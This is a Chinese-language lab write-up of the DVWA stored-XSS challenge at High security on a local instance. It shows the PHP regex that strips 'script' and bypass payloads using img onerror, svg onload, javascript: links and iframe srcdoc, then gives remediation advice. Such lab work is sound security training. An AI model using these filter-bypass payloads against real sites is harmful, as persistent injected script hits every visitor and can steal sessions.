# DVWA XSS存储型 High

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_s/
Security Level: high（小皮面板部署）

# 请求

POST 提交，Name 和 Message 两个字段**都**过了 script 正则：

```http
POST /dvwa/vulnerabilities/xss_s/ HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=high
Content-Type: application/x-www-form-urlencoded

txtName=<payload>&mtxMessage=<payload>&btnSign=Sign+Guestbook
```

后端源码（High）：

```php
$name    = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t(.*)/i', '', $name );
$message = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t(.*)/i', '', $message );
```

与反射型 High 相同的正则：`/i` 不分大小写、`.*` 贪婪匹配——
script 的所有变体（含嵌套双写）全部被删，且 **name 和 message 都在过滤**，
没有 Medium 那种"漏网字段"。剩下的出路依然是换标签。

# Payload
```
<img src=x onerror=alert('1')>
#→ 正则只认 script 一个标签，img 的 onerror 原样通过，触发弹窗
<svg onload=alert('1')>
#→ 同理 svg 的 onload 事件，payload 里没有 script 字样
<a href="javascript:alert('Hacker')">点击</a>
#→ JavaScript 伪协议，href 属性里执行 JS，正则管不到属性值
<iframe srcdoc="<script>sleat='javascript:alert(document.cookie)'</script>"> </iframe>
#→ 注意：srcdoc 里的 <script> 同样会被本关正则删掉（过滤作用于整个提交字符串），此写法会被剪坏；可用变体是 srcdoc 内嵌不含 script 的标签：
<iframe srcdoc="<img src=1 onerror=alert('绕过')"> </iframe>
#→ srcdoc + img onerror：框架内嵌 HTML，无 script 字样，可触发
```

# 关键响应
```text
script 各变体（含大小写、双写、srcdoc 内嵌） → 全部被正则整段删除，无弹窗
<img onerror> / <svg onload>                 → 弹窗"1"，每个访问留言板的人都触发（持久化）
<a href="javascript:...">                    → 点击"点击"链接后弹窗
<iframe srcdoc + img>                        → 框架内弹窗
```

# 总结

- High 把 Medium 漏掉的口子补上了：正则不分大小写、贪婪匹配删 script，且 **name 和 message 一视同仁**——Medium 的"换字段"打法失效。
- 剩余出路与反射型 High 一致：img/svg 事件标签、JavaScript 伪协议、iframe srcdoc（内嵌内容也不能含 script 字样）。
- srcdoc 里写 `<script>` 会被同一正则剪坏——过滤作用于**整个提交字符串**，不区分主标签和属性值，嵌套进属性里的 script 也躲不掉。
- 根本问题不变：**输出没有做 HTML 编码**，黑名单只删 script 一个标签，img/svg/伪协议永远在名单外。Impossible 关用 htmlspecialchars + token 根治。

# 修复建议

1. **输出编码（根本修复）**：`htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` 回显前转义，任何标签和伪协议都变纯文本。
2. **HttpOnly**：会话 Cookie 加 HttpOnly，存储型持久化窃取 cookie 失效。
3. **CSP**：`script-src 'self'` 禁内联脚本与 javascript: 伪协议；`frame-src` 限制 iframe。
4. **服务端白名单校验**：name/message 只允许字母数字与常规标点，入口挡掉尖括号与事件属性。
5. **不要用黑名单删标签**：正则删 script 只能当临时缓解，黑名单思路注定漏（img/svg/伪协议/srcdoc……）。